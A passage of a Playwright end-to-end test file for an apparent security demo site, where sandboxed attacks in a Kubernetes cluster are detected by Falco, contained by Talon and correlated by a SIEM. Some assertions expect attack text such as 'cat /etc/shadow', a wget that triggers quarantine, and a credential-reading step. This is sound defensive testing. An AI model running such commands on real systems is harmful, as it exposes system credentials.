    await expect(arms.first().locator(".chip")).toHaveText(/^Contained [\d.]+ (ms|s) after the alert$/, { timeout: 15_000 });
    await expect(arms.first().locator(".armsum__steps li")).toHaveText([/Pod started$/, /Falco: Terminal shell in container$/, /Talon deleted the pod$/, /Pod gone$/]);
    await expect(arms.nth(1).locator(".armsum__steps li").nth(2)).toHaveText("Nothing answered");
    // Each step is one line at this width.
    // Read in one go: a redraw between finding the spans and measuring them would measure detached ones.
    const lines = await c.locator(".armsum__steps li span").evaluateAll((els) => els.map((e) => e.getClientRects().length));
    expect(lines.length).toBeGreaterThan(0);
    for (const n of lines) expect(n).toBe(1);
    // The long parts are folded: the pod's record, what was executed, the explanation, the ids, the raw data.
    const details = c.locator(".console__details");
    await expect(details).not.toHaveAttribute("open", "");
    for (const sel of [".card--pod", ".card--exec", ".console__foot", ".verify", ".console__raw"]) await expect(c.locator(sel)).toBeHidden();
    await expect(c.locator(".console__sub")).not.toContainText("Run ");
    await details.locator("> summary").click();
    for (const sel of [".card--pod", ".card--exec", ".console__foot", ".verify", ".console__raw"]) await expect(c.locator(sel)).toBeVisible();
    await expect(c.locator(".console__foot")).toContainText("Same image, same policies, same attack");
    await noHorizontalScroll(page);
    expect(problems).toEqual([]);
  });
});

test.describe("narrow screens", () => {
  test("no horizontal scroll at 360 px with a finished run, Technical Mode and every panel open", { tag: "@default" }, async ({ page }) => {
    await page.setViewportSize({ width: 360, height: 780 });
    await page.goto("/?mock=1&mock-speed=0.2");
    await page.locator("#tech-toggle").click();
    await page.locator('.scenario[data-scenario="network-tool"] .scenario__alt').click();
    await expect(page.locator("#console .browser")).toHaveAttribute("data-status", "unreachable");
    await page.locator("#console .console__details > summary").click();
    await page.locator("#console .verify > summary").click();
    await page.locator("#console .rawlog > summary").click();
    await noHorizontalScroll(page);
  });
});

test.describe("technical mode", () => {
  test("toggles raw detail, is announced as a pressed button and persists", { tag: "@default" }, async ({ page }) => {
    await allActivity(page);
    const problems = guardConsole(page);
    await page.goto("/?mock=1");
    const toggle = page.locator("#tech-toggle");
    await expect(toggle).toHaveAttribute("aria-pressed", "false");
    await expect(page.locator("#console .console__raw")).toBeHidden();
    await toggle.click();
    await expect(toggle).toHaveAttribute("aria-pressed", "true");
    await expect(page.locator("html")).toHaveAttribute("data-tech", "on");
    // The raw data is behind the console's Details (2026-10-14), in Technical Mode only.
    await page.locator("#console .console__details > summary").click();
    await expect(page.locator("#console .console__raw")).toBeVisible();
    await expect(page.locator("#console .console__raw")).toContainText("Falco output fields");
    await expect(page.locator("#console .console__raw")).toContainText("kubernetes:terminate");
    await expect(page.locator("#limits-panel")).toContainText("attacks left per 10 min");
    await page.reload();
    await expect(page.locator("html")).toHaveAttribute("data-tech", "on");
    await expect(page.locator("#tech-toggle")).toHaveAttribute("aria-pressed", "true");
    await page.locator("#tech-toggle").click();
    await page.reload();
    await expect(page.locator("#tech-toggle")).toHaveAttribute("aria-pressed", "false");
    await expect(page.locator("#console .console__raw")).toBeHidden();
    await noHorizontalScroll(page);
    expect(problems).toEqual([]);
  });

  test("the default view is short: the hero, the terminal with the tour, then the open sections numbered as in Technical Mode; Technical Mode shows the rest", { tag: "@default" }, async ({ page, isMobile }) => {
    const problems = guardConsole(page);
    await page.goto("/?mock=1");
    const hidden = ["#console", "#timeline", ".launcher", "#objectives-fold", ".hero__secondary"];
    for (const sel of hidden) await expect(page.locator(sel).first(), sel).toBeHidden();
    await expect(page.locator(".site-nav a:visible")).toHaveText(["Attack it", "SIEM", /^How( it works)?$/, "Evidence"], { useInnerText: true });
    // Evidence, Posture and Verify are sections like the others, open on a first visit: one
    // numbering, 01..06, the same in both views (no card, no jump).
    await expect(page.locator("#correlation")).toBeVisible();
    for (const id of ["#evidence", "#posture", "#verify"]) {
      await expect(page.locator(id)).toBeVisible();
      await expect(page.locator(`${id} .section__toggle`)).toHaveAttribute("aria-expanded", "true");
    }
    // The stylesheet's counter steps on each shown eyebrow of an ungrouped section (a computed style
    // does not resolve counter()), so the sections it numbers, in order, are these.
    const numbers = () =>
      page.evaluate(() =>
        [...document.querySelectorAll<HTMLElement>("main > .section:not([data-group])")]
          .filter((s) => s.querySelector(".section__head > .eyebrow")?.getClientRects().length)
          .map((s) => s.id),
      );
    const expected = ["attack", "correlation", "how", "evidence", "posture", "verify"];
    expect(await numbers()).toEqual(expected);
    await expect(page.locator("#curious")).toHaveCount(0);
    await expect(page.locator("#tech-toggle")).toHaveAttribute("title", "Show the raw run data, the command palette, the one-click attacks and the run history");
    // The terminal alone, the tour's step offering its one command as a chip; no palette, no "This run".
    const term = page.locator("#terminal");
    await term.getByRole("button", { name: /Open the terminal/ }).click();
    await expect(page.locator("#term-input")).toBeEnabled({ timeout: 10_000 });
    await expect(term.locator(".term__palette")).toBeHidden();
    await expect(term.locator(".term__side")).toBeHidden();
    if (!isMobile) {
      const chip = page.locator('#tour-steps .tour__step[data-current="true"] .tour__cmd');
      await expect(chip).toHaveText(/id$/);
      await chip.click();
      await expect(page.locator("#term-input")).toHaveValue("id");
    }
    // Technical Mode: everything, and the same numbers.
    await page.locator("#tech-toggle").click();
    for (const sel of ["#console", "#timeline", ".launcher", "#evidence", "#posture", "#verify", ".hero__secondary"]) await expect(page.locator(sel).first(), sel).toBeVisible();
    await expect(term.locator(".term__palette")).toBeVisible();
    await expect(term.locator(".term__side")).toBeVisible();
    expect(await numbers()).toEqual(expected);
    expect(problems).toEqual([]);
  });

  test("before a session the attack stage is as tall as what it holds", { tag: "@default" }, async ({ page, isMobile }) => {
    await page.setViewportSize(isMobile ? { width: 390, height: 844 } : { width: 1920, height: 1080 });
    await page.goto("/?mock=1");
    await expect(page.locator("#terminal .term-start__btn")).toBeVisible();
    const gap = await page.evaluate(() => {
      const stage = document.querySelector(".attack-stage")!.getBoundingClientRect();
      const kids = [...document.querySelectorAll(".attack-stage > *")].map((e) => e.getBoundingClientRect()).filter((r) => r.height > 0);
      return stage.bottom - Math.max(...kids.map((r) => r.bottom));
    });
    // (On a phone the rows' own margins, 1 and 1.5 rem, end the stage.)
    expect(gap).toBeLessThanOrEqual(isMobile ? 48 : 8);
  });

  test("a link to #posture in the default view opens the section", { tag: "@default" }, async ({ page }) => {
    await page.goto("/?mock=1#posture");
    await expect(page.locator("#posture")).toBeVisible();
    await expect(page.locator("#posture .section__toggle")).toHaveAttribute("aria-expanded", "true");
    await expect(page.locator("#posture-title")).toBeInViewport();
    // The footer's link to #verify does the same from a fresh page (once the SIEM's section, which
    // shows when the SIEM answers, has stopped moving what is below it).
    await page.goto("/?mock=1");
    await expect(page.locator("#correlation")).toBeVisible();
    await page.locator('footer a[href="#verify"]').click();
    await expect(page.locator("#verify")).toBeVisible();
    await expect(page.locator("#verify-title")).toBeInViewport();
  });
});

test.describe("against the API deployed today (serve.mjs --live-api: JSON 404 on the new endpoints)", () => {
  test("the one-click scenarios are the attack section: no terminal, no twin, no stats, nothing sent", async ({ page }) => {
    // #how is opened so its lead is rendered: with the layer explanation visible, the hidden
    // needs-terminal span is correctly excluded from innerText (a folded element's innerText would
    // still carry it). What matters is that nothing a visitor can read mentions a terminal.
    await openSections(page);
    test.setTimeout(40_000);
    const problems = guardConsole(page);
    const requests: string[] = [];
    page.on("request", (r) => {
      if (r.url().includes("/api/") && !r.url().includes("/api/events")) requests.push(`${r.method()} ${new URL(r.url()).pathname}`);
    });
    await page.goto("http://127.0.0.1:4175/");
    await expect(page.locator(".scenario")).toHaveCount(4);
    // The page learnt there is no terminal: the hero and the section say what is there instead.
    await expect(page.locator("#hero-cta")).toHaveText("Launch an attack");
    await expect(page.locator("#attack-title")).toHaveText("Launch a real attack");
    await expect(page.locator(".terminal-wrap")).toBeHidden();
    await expect(page.locator(".launcher__head")).toBeHidden();
    await expect(page.getByText("Open the terminal")).toHaveCount(0);
    await expect(page.locator("#how .section__lead")).not.toContainText("terminal", { useInnerText: true });
    // That API ignores ?compare=1 and would start an ordinary run: the one plain button, no twin.
    await expect(page.locator(".scenario__alt")).toHaveCount(0);
    await expect(page.locator(".launcher__note")).toHaveCount(0);
    await expect(page.locator(".scenario .btn--attack")).toHaveCount(4);
    await expect(page.locator(".scenario .btn--attack").first()).toHaveText(/Launch attack/);
    await expect(page.locator("#hero-stats")).toBeHidden();
    await page.waitForTimeout(3000);
    // Loading the page posts nothing, and asks for the missing endpoints once each, not on a loop.
    expect(requests.filter((r) => r.startsWith("POST"))).toEqual([]);
    expect(requests.filter((r) => r === "GET /cluster/api/stats").length).toBeLessThanOrEqual(1);
    expect(requests.filter((r) => r === "GET /cluster/api/scenarios/terminal/details").length).toBeLessThanOrEqual(1);
    expect(requests.filter((r) => r.startsWith("GET /cluster/api/runs/")).length).toBeLessThanOrEqual(1);
    await noHorizontalScroll(page);
    expect(problems).toEqual([]);
  });
});

test.describe("a terminal session replayed as the API publishes it (serve.mjs --terminal-api)", () => {
  for (const [label, base] of [["", "http://127.0.0.1:4176/"], [" (the catalogue answering after the replay)", "http://127.0.0.1:4177/"]]) {
  test(`joined mid-session: backfilled in order, watched read-only, summarised from the API's own events${label}`, async ({ page }) => {
    const problems = guardConsole(page);
    const backfills: string[] = [];
    const posts: string[] = [];
    page.on("request", (r) => {
      if (/\/api\/runs\/[0-9a-f]{16}$/.test(r.url())) backfills.push(r.url());
      if (r.method() !== "GET") posts.push(`${r.method()} ${r.url()}`);
    });
    await page.goto(base);
    const term = page.locator("#terminal");
    // The replay held only the run's later events; the page still knows it is a live terminal run.
    await expect(term.locator(".term__status")).toContainText("read-only");
    // The backfill fills in what came before, in the order the API published it.
    await expect(term.locator(".term__cmd[data-seq]")).toHaveCount(3, { timeout: 10_000 });
    expect(await term.locator(".term__cmd[data-seq]").evaluateAll((els) => els.map((e) => e.getAttribute("data-seq")))).toEqual(["1", "2", "3"]);
    await expect(term.locator('.term__cmd[data-seq="1"] .term__cmdout')).toContainText("Connection refused");
    // Then the session ends live: the summary is read from the run's own responses.
    const summary = term.locator(".term__summary");
    await expect(summary).toBeVisible({ timeout: 10_000 });
    await expect(summary.locator(".term__sumlead")).toContainText("Quarantined after wget");
    await expect(summary.locator(".term__sumlead")).toContainText("under them after cat /etc/shadow");
    const stat = (label: string) => summary.locator(".term__sumstats div", { has: page.locator("dt", { hasText: label }) }).locator("dd");
    await expect(stat("Quarantined after their Enter")).toHaveText("220 ms");
    await expect(stat("Killed after their Enter")).toHaveText("150 ms");
    await expect(stat("Falco to response")).toHaveText("110 ms");
    const ended = summary.locator(".deflayer__entry", { has: page.locator(".deflayer__ended") }).locator("code");
    await expect(ended).toHaveText(["cat /etc/shadow"]);
    expect(backfills).toHaveLength(1);
    expect(posts).toEqual([]); // a watcher sends nothing
    await expect(term.locator(".term__obj")).toHaveCount(5); // the catalogue's objectives, filled in
    await noHorizontalScroll(page);
    expect(problems).toEqual([]);
  });
  }
});

test.describe("real EventSource against a streaming server", () => {
  test("opens exactly one long-lived stream, keeps it open and shows the replay", async ({ page }) => {
    await allActivity(page);
    test.skip(!!process.env.BASE_URL, "needs the local --stub-events server");
    test.setTimeout(60_000);
    const stub = "http://127.0.0.1:4174";
    const requests: string[] = [];
    const failed: string[] = [];
    page.on("request", (r) => {
      if (r.url().includes("/api/events")) requests.push(r.resourceType());
    });
    page.on("requestfailed", (r) => {
      if (r.url().includes("/api/events")) failed.push(`${r.resourceType()} ${r.failure()?.errorText}`);
    });
    await page.goto(`${stub}/`);
    await expect(page.locator("#timeline-conn")).toHaveAttribute("data-state", "open");
    await expect(page.locator(".run").first()).toBeVisible();
    // The replayed run carries every extension event; the console renders them from the real stream,
    // and degrades (no details endpoint behind the stub) instead of breaking.
    const consoleEl = page.locator("#console");
    await expect(consoleEl.locator('.hop[data-hop="effect"]')).toHaveAttribute("data-state", "lit");
    await expect(consoleEl.locator(".phase")).toHaveCount(4);
    await expect(consoleEl.locator(".browser")).toHaveAttribute("data-status", "gone");
    await expect(consoleEl.locator(".card--exec")).toContainText("does not publish scenario details");
    await expect(page.locator("#header-conn")).toContainText("cluster live");
    await page.waitForTimeout(20_000);
    await expect(page.locator("#timeline-conn")).toHaveAttribute("data-state", "open");
    // Exactly one request from this page, made by the browser's EventSource (not a fetch), never
    // aborted. Counted per page: the desktop and phone projects share the stub server.
    expect(requests).toEqual(["eventsource"]);
    expect(failed).toEqual([]);
  });
});

test.describe("event stream reconnects", () => {
  test("refused and stalled streams: one steady countdown per attempt, Retry-After honoured, then live", async ({ page }) => {
    test.setTimeout(60_000);
    const problems = guardConsole(page);
    await page.goto("/?mock=1&mock-stream-refuse=3&mock-stream-retry-after=2&mock-stream-stall=1");
    const conn = page.locator("#timeline-conn");
    const samples = new Map<string, number[]>();
    const deadline = Date.now() + 45_000;
    while (Date.now() < deadline && (await conn.getAttribute("data-state")) !== "open") {
      // Key and text read in one evaluation: two separate reads could straddle a new attempt and
      // pair the old attempt's key with the new countdown.
      const sample = await conn.evaluate((el) => {
        const r = el.querySelector(".conn__retry");
        return r ? { key: r.getAttribute("data-deadline") ?? "", text: r.textContent ?? "" } : null;
      });
      if (sample) {
        const m = /next attempt in (\d+) s/.exec(sample.text);
        if (sample.key && m) samples.set(sample.key, [...(samples.get(sample.key) ?? []), Number(m[1])]);
      }
      await page.waitForTimeout(100);
    }
    await expect(conn).toHaveAttribute("data-state", "open");
    // At least the two refusals whose probe saw the 429 announced a countdown.
    expect(samples.size).toBeGreaterThanOrEqual(2);
    const firsts = [...samples.values()].map((v) => v[0]);
    // The first refusal's backoff is under a second; Retry-After (2 s) must win over it.
    expect(firsts[0]).toBeGreaterThanOrEqual(2);
    for (const values of samples.values()) {
      for (let i = 1; i < values.length; i++) expect(values[i]).toBeLessThanOrEqual(values[i - 1]);
    }
    // Live again: the replayed history run is on the timeline.
    await expect(page.locator(".run").first()).toBeVisible();
    expect(problems).toEqual([]);
  });
});

test.describe("accessibility basics", () => {
  test("skip link is the first stop and moves focus to main", async ({ page, isMobile }) => {
    test.skip(isMobile, "keyboard navigation is a desktop concern");
    await page.goto("/?mock=1");
    await page.keyboard.press("Tab");
    const skip = page.getByRole("link", { name: "Skip to content" });
    await expect(skip).toBeFocused();
    await page.keyboard.press("Enter");
    await expect(page.locator("main")).toBeFocused();
  });

  test("theme toggle switches and persists", async ({ page }) => {
    await page.emulateMedia({ colorScheme: "dark" });
    await page.goto("/?mock=1");
    const toggle = page.locator("#theme-toggle");
    await expect(toggle).toHaveAttribute("aria-label", "Switch to light theme");
    await toggle.click();
    await expect(page.locator("html")).toHaveAttribute("data-theme", "light");
    const bg = await page.evaluate(() => getComputedStyle(document.body).backgroundColor);
    expect(bg).toBe("rgb(245, 244, 239)");
    await page.reload();
    await expect(page.locator("html")).toHaveAttribute("data-theme", "light");
  });

  test("reduced motion stops the animations", async ({ page }) => {
    await page.emulateMedia({ reducedMotion: "reduce" });
    await page.goto("/?mock=1");
    await expect(page.locator("#timeline-conn")).toHaveAttribute("data-state", "open");
    const anim = await page.locator("#timeline-conn .conn__dot").evaluate((el) => getComputedStyle(el).animationName);
    expect(anim).toBe("none");
  });

  test("reduced motion skips the replay: hops light as their events arrive", async ({ page }) => {
    await page.emulateMedia({ reducedMotion: "reduce" });
    await page.goto("/?mock=1&mock-speed=0.3");
    await page.locator('.scenario[data-scenario="shell-in-container"] .scenario__alt').click();
    const consoleEl = page.locator("#console");
    // At 0.3x the whole chain is ~0.3 s; a 600 ms dwell per hop would need several seconds.
    await expect(consoleEl.locator(".hop[data-state=lit]")).toHaveCount(8, { timeout: 2_500 });
    await expect(consoleEl.locator(".replay-badge")).toContainText("Real time");
    await expect(consoleEl.getByRole("button", { name: "Replay slowly" })).toBeHidden();
  });
});

test.describe("credibility on the production bundle (ADR 0035; serve.mjs --terminal-api, not ?mock)", () => {
  const CRED = "http://127.0.0.1:4176/";

  test("above the fold: the live diagram and counters, no evidence card or provenance in the hero; the record and the verify panel are below", async ({ page, isMobile }) => {
    const problems = guardConsole(page);
    if (!isMobile) await page.setViewportSize({ width: 1280, height: 720 });
    await page.goto(CRED);
    // The hero is the live diagram now (site redesign 2026-10-12, ADR 0035 amendment): it is above the
    // fold, and it carries no provenance and no evidence card.
    const diagram = page.locator("#diagram");
    await expect(diagram).toBeVisible();
    await expect(page.locator("#hero-stats")).toBeVisible();
    await hasNoProvenance(page);
    await expect(page.locator("#top .evcard")).toHaveCount(0);
    const box = await page.evaluate(() => {
      const r = (s: string) => (document.querySelector(s) as HTMLElement).getBoundingClientRect();
      return { scrollY: window.scrollY, diagram: r("#diagram").top };
    });
    expect(box.scrollY).toBe(0);
    if (!isMobile) expect(box.diagram).toBeLessThan(720);
    // The diagram's status line reports the last real run (its path lit on load), not a JSON dump.
    await expect(page.locator("#diagram-status")).toContainText(/answered|detected|no detection|attack in progress/);
    // The page order is unchanged, and the full evidence record lives in #evidence (open on a first visit).
    expect(await page.evaluate(() => [...document.querySelectorAll("main > section")].map((el) => el.id))).toEqual(PAGE_ORDER);
    const card = page.locator("#evidence-card .evcard");
    await expect(card).toBeVisible();
    await expect(card.locator(".evlist__item").first()).toContainText(/\d\d:\d\d:\d\d\.\d{3} CES?T/);
    // The verify panel is reached by the one footer link; its provenance is there, never in the hero.
    await expect(page.locator('a[href="#verify"]')).toHaveCount(1);
    const link = page.locator('footer.site-footer a[href="#verify"]');
    await expect(link).toHaveText("Verify the running images");
    await expect(page.locator("#verify-title")).not.toBeInViewport();
    await link.click();
    await expect(page.locator("#verify-title")).toBeInViewport();
    await expect(page.locator('#verify-panel [data-image="api"]')).toContainText("0448cff");
    expect(problems).toEqual([]);
  });

  test("the server time follows the ticks; loading the page sends nothing but GETs", async ({ page }) => {
    await openSections(page);
    await allActivity(page);
    test.setTimeout(40_000);
    const problems = guardConsole(page);
    const nonGet: string[] = [];
    page.on("request", (r) => {
      if (r.url().includes("/api/") && r.method() !== "GET") nonGet.push(`${r.method()} ${r.url()}`);
    });
    await page.goto(CRED);
    const server = page.locator("#liveness .liveness__server");
    await expect(server).toBeVisible();
    const first = await server.getAttribute("datetime");
    // The tick's `at`, rendered in Polish time: the attribute is the UTC instant, the text its Warsaw
    // wall clock with CET or CEST, whatever the zone of the browser or the host (ADR 0035, 2026-10-06).
    expect(first).toMatch(/Z$/);
    expect(Math.abs(Date.parse(first as string) - Date.now())).toBeLessThan(5000);
    await expect(server).toHaveText(/^\d{4}-\d\d-\d\d \d\d:\d\d:\d\d CES?T$/);
    const [iso, text] = await server.evaluate((el) => [(el as HTMLTimeElement).dateTime, el.textContent ?? ""]);
    const wall = new Intl.DateTimeFormat("sv-SE", { timeZone: "Europe/Warsaw", year: "numeric", month: "2-digit", day: "2-digit", hour: "2-digit", minute: "2-digit", second: "2-digit", hourCycle: "h23" }).format(new Date(iso));
    const offsetH = Math.round((Date.parse(`${wall.replace(" ", "T")}Z`) - Math.floor(Date.parse(iso) / 1000) * 1000) / 3_600_000);
    expect(text).toBe(`${wall} ${offsetH === 2 ? "CEST" : "CET"}`);
    await expect.poll(() => server.getAttribute("datetime"), { timeout: 6000 }).not.toBe(first);
    await expect(page.locator("#liveness")).toContainText("API up");
    await expect(page.locator("#ticker .ticker__item").first()).toBeVisible();
    await expect(page.locator("#posture-panel .tile").first()).toContainText("stale config, nothing running violates");
    await page.waitForTimeout(10_000);
    expect(nonGet).toEqual([]);
    expect(problems).toEqual([]);
  });

  test("ticks without new events change no element of the ticker (nothing re-announced, focus kept)", async ({ page }) => {
    await openSections(page);
    test.setTimeout(40_000);
    await page.goto(CRED);
    await expect(page.locator("#liveness .liveness__server")).toBeVisible();
    // The replayed session ends live about 2.5 s after the connect; after that only ticks arrive.
    await page.waitForTimeout(4000);
    await page.evaluate(() => {
      const w = window as unknown as { tickerMutations: number };
      w.tickerMutations = 0;
      new MutationObserver((records) => (w.tickerMutations += records.filter((r) => r.type === "childList").length)).observe(document.getElementById("ticker") as HTMLElement, { childList: true, subtree: true });
    });
    const server = page.locator("#liveness .liveness__server");
    const before = await server.getAttribute("datetime");
    await page.waitForTimeout(10_000);
    expect(await server.getAttribute("datetime")).not.toBe(before); // ticks did arrive
    expect(await page.evaluate(() => (window as unknown as { tickerMutations: number }).tickerMutations)).toBe(0);
  });

  // The site uses the visitor's system fonts, and a CI runner's (or a visitor's) can be much wider
  // than the ones this suite usually runs with. The same invariants hold with a deliberately wide
  // fallback forced in: DejaVu Sans (Verdana, else the default sans) with extra letter spacing,
  // appended to the stylesheet on its way in (an injected <style> would break the page's CSP).
  for (const wide of [false, true]) {
    const fonts = wide ? " (a wide font forced in)" : "";

    test(`no horizontal scroll at 360 and 320 px with the live policy names${fonts}`, async ({ page }) => {
    await openSections(page);
      await allActivity(page);
      if (wide) await wideFonts(page);
      for (const width of [360, 320]) {
        await page.setViewportSize({ width, height: 780 });
        await page.goto(CRED);
        if (wide) expect(await page.evaluate(() => getComputedStyle(document.body).fontFamily)).toContain("DejaVu Sans");
        await expect(page.locator("#posture-panel table", { hasText: "autogen-validate-registries" })).toBeAttached();
        await expect(page.locator("#evidence-card .evcard")).toBeVisible();
        await expect(page.locator("#console .hop").first()).toBeVisible();
        await noHorizontalScroll(page);
      }
    });

    test(`the live diagram is above the fold at 1280x720, the hero's name is one line and carries no provenance${fonts}`, async ({ page, isMobile }) => {
      test.skip(isMobile, "a desktop viewport");
      if (wide) await wideFonts(page);
      await page.setViewportSize({ width: 1280, height: 720 });
      await page.goto(CRED);
      if (wide) expect(await page.evaluate(() => getComputedStyle(document.body).fontFamily)).toContain("DejaVu Sans");
      await expect(page.locator("#diagram")).toBeVisible();
      await hasNoProvenance(page);
      await expect(page.locator("#top .evcard")).toHaveCount(0);
      const m = await page.evaluate(() => ({
        scrollY: window.scrollY,
        diagram: (document.getElementById("diagram") as HTMLElement).getBoundingClientRect().top,
        titleLines: Math.round((document.getElementById("hero-title") as HTMLElement).getBoundingClientRect().height / parseFloat(getComputedStyle(document.getElementById("hero-title") as HTMLElement).lineHeight)),
      }));
      expect(m.scrollY).toBe(0);
      expect(m.diagram).toBeLessThan(720);
      expect(m.titleLines, "the name stays on one line").toBe(1);
    });
  }

  test("?mock=1 on the production bundle is an ordinary query: no banner, no mock, the real header", async ({ page }) => {
    await page.goto(`${CRED}?mock=1`);
    await expect(page.locator("#header-conn")).toContainText("cluster");
    await expect(page.locator("#mock-banner")).toHaveCount(0);
    expect(await page.evaluate(() => (window as unknown as { sdpMock?: unknown }).sdpMock === undefined)).toBe(true);
    expect(await page.evaluate(() => document.documentElement.dataset.mock)).toBeUndefined();
  });

  for (const [label, base] of [["the interactive API before ADR 0035 (--terminal-api --no-cred)", "http://127.0.0.1:4178/"], ["the API deployed before the terminal (--live-api)", "http://127.0.0.1:4175/"]]) {
    test(`degrades on ${label}: provenance unavailable, liveness without server time, posture as before`, async ({ page }) => {
    await openSections(page);
      const problems = guardConsole(page);
      await page.goto(base);
      await expect(page.locator("#verify-panel")).toContainText("API provenance unavailable");
      await hasNoProvenance(page);
      await expect(page.locator("#posture-panel .tile")).toHaveCount(4);
      await expect(page.locator("#posture-panel .tile__list")).toHaveCount(0);
      await expect(page.locator("#posture-panel")).toContainText("Runtime, last 24 h");
      // No tick from an older API: the line appears 3 s after the stream opened, without a server time.
      await expect(page.locator("#liveness")).toContainText("posture refreshed", { timeout: 8000 });
      await expect(page.locator("#liveness")).not.toContainText("server time");
      await expect(page.locator("#evidence-card .evcard")).toBeVisible();
      expect(problems).toEqual([]);
    });
  }
});

test.describe("a side-by-side run, contained with the twin still held (serve.mjs --terminal-api --twin)", () => {
  test("the card says contained, names the guarded pod and labels each event by pod; the history and the console name the pod", async ({ page }) => {
    await openSections(page);
    await allActivity(page);
    const problems = guardConsole(page);
    await page.goto("http://127.0.0.1:4179/");
    const pod = "scenario-network-tool-7e57aaaaaa";
    const card = page.locator("#evidence-card .evcard");
    // The chip says contained and the run is still going (the twin is held): the header agrees with the chip.
    await expect(card.locator(".evcard__head .chip")).toHaveText("Contained");
    await expect(card.locator(".evcard__eyebrow")).toHaveText("Attack contained");
    // The twin's Falco event (sandbox-unguarded) does not take the pod's name off the card.
    await expect(card.locator(".evcard__facts > div", { has: page.locator("dt", { hasText: /^Pod$/ }) }).locator("dd")).toHaveText(pod);
    await expect(card.locator(".evlist__item")).toHaveCount(3);
    await expect(card.locator(".evlist__item .tag--arm")).toHaveText(["guarded", "twin, unguarded", "guarded"]);
    await expect(card.locator(".evlist__item").nth(1)).toHaveAttribute("data-type", "falco");
    await expect(page.locator("#evidence .evdetail .tag--arm")).toHaveText(["guarded", "twin, unguarded", "guarded"]);
    const attack = page.locator('#timeline .run[data-run="7e57aaaaaaaaaaaa"] .stage--attack');
    await expect(attack).toContainText(pod);
    await expect(attack).not.toContainText("not a sandbox pod");
    await expect(page.locator("#console .twin")).toBeVisible();
    // The pod's name is in its record under Details; the headline says what happened to it.
    await expect(page.locator("#console .armsum")).toHaveCount(2);
    await expect(page.locator("#console .card--pod dd").first()).toHaveText(pod);
    await noHorizontalScroll(page);
    expect(problems).toEqual([]);
  });
});

test.describe("correlation (ADR 0036; serve.mjs --terminal-api --siem / --no-siem, the production bundle)", () => {
  const SIEM = "http://127.0.0.1:4180/";
  const NO_SIEM = "http://127.0.0.1:4181/";
  const section = (page: Page) => page.locator("#correlation");
  /**
   * The sections the stylesheet numbers, in order: its counter counts the eyebrows that are rendered
   * (a hidden section's is not), and a pseudo-element's counter value cannot be read from a script.
   */
  const numbered = (page: Page) =>
    page.evaluate(() => [...document.querySelectorAll("main > .section > .wrap > .section__head > .eyebrow")].filter((e) => e.getClientRects().length > 0).map((e) => e.closest("section")?.id));

  test("the section after the attack: health, SOC metrics, the incident board with its evidence timeline, the rule library; GETs only", async ({ page }) => {
    await openSections(page);
    await allActivity(page);
    test.setTimeout(45_000);
    const problems = guardConsole(page);
    const nonGet: string[] = [];
    page.on("request", (r) => {
      if (r.url().includes("/api/") && r.method() !== "GET") nonGet.push(`${r.method()} ${r.url()}`);
    });
    await page.goto(SIEM);
    const s = section(page);
    await expect(s).toBeVisible();
    expect(await page.evaluate(() => [...document.querySelectorAll("main > section")].map((el) => el.id))).toEqual(PAGE_ORDER);
    // "02 · Correlation", and How it works becomes 03.
    expect((await numbered(page)).slice(0, 5)).toEqual(["attack", "correlation", "how", "evidence", "posture"]);
    await expect(s.locator(".section__head .eyebrow")).toHaveText("Correlation");

    // The SIEM scenario first (UX stage 1), then the board; the health line is folded, its summary all ok.
    await expect(s.locator(".corr-scenario__title")).toHaveText("Make the SIEM catch what Falco cannot.");
    await expect(s.locator(".corr-scenario__state")).toHaveText("not run yet");
    await expect(s.locator(".corr-healthfold summary")).toContainText("every check ok");
    await expect(s.locator(".corr-health")).toBeHidden();
    await s.locator(".corr-healthfold summary").click();
    // The health line (decision D1): the applied commit linked, each check named.
    const health = s.locator(".corr-health");
    await expect(health.locator(".corr-health__rules")).toContainText("rules applied at commit a7cc041");
    await expect(health.locator('.corr-health__rules a[href="https://github.com/HubertMJ/self-defending-portfolio/commit/a7cc041e5d2b9f30c1a4e6b8d0f2a3c5e7f9b1d3"]')).toHaveCount(1);
    await expect(health).toContainText("ingest ok");
    await expect(health).toContainText("evidence not rewritten");
    await expect(health).toContainText("disk ok");
    await expect(health.locator(".corr-health__checked time")).toHaveText(/\d\d:\d\d:\d\d CES?T \(.+ ago\)/);

    // SOC metrics: the API's medians, the page's p95 saying what it is over.
    const tiles = s.locator(".corr-metrics .tile");
    await expect(tiles).toHaveCount(5);
    await expect(tiles.nth(1)).toContainText("Time to detect");
    await expect(tiles.nth(1).locator(".tile__value")).toHaveText("840 ms");
    await expect(tiles.nth(2).locator(".tile__value")).toHaveText("212 ms");
    await expect(tiles.nth(2)).toContainText("p95 1.8 s (3 intrusions)");
    await expect(tiles.nth(3).locator(".tile__value")).toHaveText("1 min 1 s");
    await expect(tiles.nth(4).locator(".tile__value")).toHaveText("2");
    await expect(s.locator(".corr-lag")).toContainText("falco 1.2 s · talon 860 ms · k8s-audit 2.1 s · hubble 3.4 s · api 610 ms · host –");

    // The board, newest first: the dns-exfil incident with no Falco event and the flag matched.
    const incidents = s.locator(".incident");
    await expect(incidents).toHaveCount(6);
    const dns = incidents.first();
    await expect(dns).toHaveAttribute("data-kind", "dns-exfil");
    await expect(dns.locator(".incident__brief")).toContainText("Falco saw itno");
    await expect(dns.locator(".incident__brief")).toContainText("matched the run's flag");
    // The rest is behind "Details": the steps, the links, the ids.
    await expect(dns.locator(".corr-step").first()).toBeHidden();
    await dns.locator("details.incident__details > summary").click();
    await expect(dns.locator('a[href="https://attack.mitre.org/techniques/T1048/003/"]')).toHaveCount(1);
    await expect(dns.locator('a[href="/cluster/api/runs/7e57000000000001"]')).toHaveCount(1);
    const steps = dns.locator(".corr-step");
    await expect(steps).toHaveCount(3);
    await expect(steps.first().locator("time")).toHaveText(/^\d\d:\d\d:\d\d\.\d{3} CES?T$/);
    await expect(steps.first().locator("time")).toHaveAttribute("datetime", /^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{3}Z$/);
    // A command line without a finding has no rule; the hubble finding's rule links to its Sigma file at
    // the API's commit (serve.mjs's provenance: 0448cff…).
    await expect(steps.first()).toContainText("command read-flag (T1552.001, credentials) started on sandbox/terminal-7e57000001");
    await expect(steps.first().locator("strong")).toHaveCount(0);
    await expect(steps.nth(2).locator(".tag--src")).toHaveText("hubble");
    await expect(steps.nth(2).locator('a[href="https://github.com/HubertMJ/self-defending-portfolio/blob/0448cff5a1b2c3d4e5f60718293a4b5c6d7e8f90/siem/rules/dns-exfil-label.yml#L1"]')).toHaveCount(1);
    // Pinned first, the most severe leading: caught by correlation, not by Falco (UX stage 1).
    await expect(s.locator(".corr-tier--pinned .incident")).toHaveCount(4);
